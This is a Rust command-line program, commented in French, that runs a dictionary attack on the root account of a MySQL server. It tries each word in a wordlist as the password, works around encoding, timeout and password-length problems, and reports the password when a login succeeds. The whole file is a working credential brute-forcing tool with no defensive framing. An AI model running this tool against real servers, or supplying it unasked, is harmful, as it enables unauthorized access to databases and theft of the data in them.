use mysql::*;
use std::env;
use std::fs::File;
use std::io::{sink, BufRead, BufReader, Write};
use std::time::{Duration, Instant};

fn main() {
    let args: Vec<_> = env::args_os().collect();
    if args.len() < 3 {
        eprintln!("Usage: {} <serveur[:port]> <dictionnaire> [rapport]", args[0].display());
        std::process::exit(1);
    }
    // ni base, ni requête (max_allowed_packet en évite une) : un compte restreint ou expiré n'y a pas droit
    let url = format!("mysql://root@{}/?prefer_socket=false&max_allowed_packet=16777216", args[1].display());
    let server = Opts::from_url(&url).expect("Serveur invalide");
    // « root@hôte » ferait essayer le compte « root@root »
    assert!(server.get_user() == Some("root"), "Serveur invalide: le compte est toujours root");
    // mysql n'essaie que la première adresse d'un nom, souvent ::1 pour localhost
    let host = match &*server.get_ip_or_hostname() { "localhost" => "127.0.0.1", host => host }.to_owned();
    let server = OptsBuilder::from_opts(server)
        .ip_or_hostname(Some(host))
        .additional_capabilities(consts::CapabilityFlags::CLIENT_CAN_HANDLE_EXPIRED_PASSWORDS)
        // un port HTTP attend sans rien dire ; un serveur MySQL peut tarder, le temps d'un DNS inverse
        .read_timeout(Some(Duration::from_secs(30)));
    let dictionary = BufReader::new(File::open(&args[2]).expect("Dictionnaire illisible"));
    let mut report: Box<dyn Write> = match args.get(3) {
        Some(path) => Box::new(File::create(path).expect("Rapport impossible à créer")),
        None => Box::new(sink()),
    };
    let start = Instant::now();
    for (i, line) in dictionary.split(b'\n').enumerate() {
        let line = line.expect("Dictionnaire illisible");
        let word = line.trim_ascii_end();
        // mysql n'accepte qu'un mot de passe en UTF-8 : un mot qui ne l'est pas est lu comme du Latin-1
        let password = std::str::from_utf8(word)
            .map_or_else(|_| word.iter().map(|&b| b as char).collect(), String::from);
        // au-delà de 213 octets, il déborde du bloc RSA de caching_sha2_password (MySQL 8) et mysql panique
        if password.len() > 213 {
            eprintln!("essai {i}: trop long, ignoré: {password}");
            writeln!(report, "Trop long, ignoré: {password}").unwrap();
            continue;
        }
        match Conn::new(server.clone().pass(Some(&password))) {
            Ok(_) => {
                println!("[+] Mot de passe trouvé: {password}");
                writeln!(report, "Mot de passe trouvé en {:.1?}: {password}", start.elapsed()).unwrap();
                return;
            }
            // 28000 : accès refusé ; les autres erreurs, panne ou limite du compte, arrivent aussi avec le bon mot
            Err(Error::MySqlError(e)) if e.state == "28000" => {
                eprintln!("essai {i}: {password}");
                writeln!(report, "Refusé: {password} ({e})").unwrap();
            }
            Err(e) => {
                eprintln!("[!] Arrêt sur « {password} »: {e}");
                writeln!(report, "Arrêt sur « {password} »: {e}").unwrap();
                std::process::exit(1);
            }
        }
    }
    println!("[-] Mot de passe non trouvé");
    writeln!(report, "Mot de passe non trouvé en {:.1?}", start.elapsed()).unwrap();
}
